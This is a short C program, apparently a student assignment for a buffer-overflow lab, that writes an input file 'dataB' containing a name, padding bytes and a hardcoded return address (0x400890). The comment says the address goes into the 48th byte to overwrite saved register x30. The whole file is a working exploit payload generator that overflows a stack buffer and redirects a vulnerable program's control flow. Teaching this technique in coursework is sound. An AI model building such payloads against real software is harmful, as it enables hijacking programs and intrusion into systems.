/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>

int main() {
    FILE* psFile;
    unsigned long targetAddr = 0x400890;
    psFile = fopen("dataB", "w");
    int buffer;

    char name[] = "Vincent and Rashmiya";
    fwrite(&name, sizeof(char), sizeof name, psFile);

    for (buffer = 21; buffer <= 47; buffer++) {
        fputc('B', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fputc('\n', psFile);
    fclose(psFile);

    return 0;

}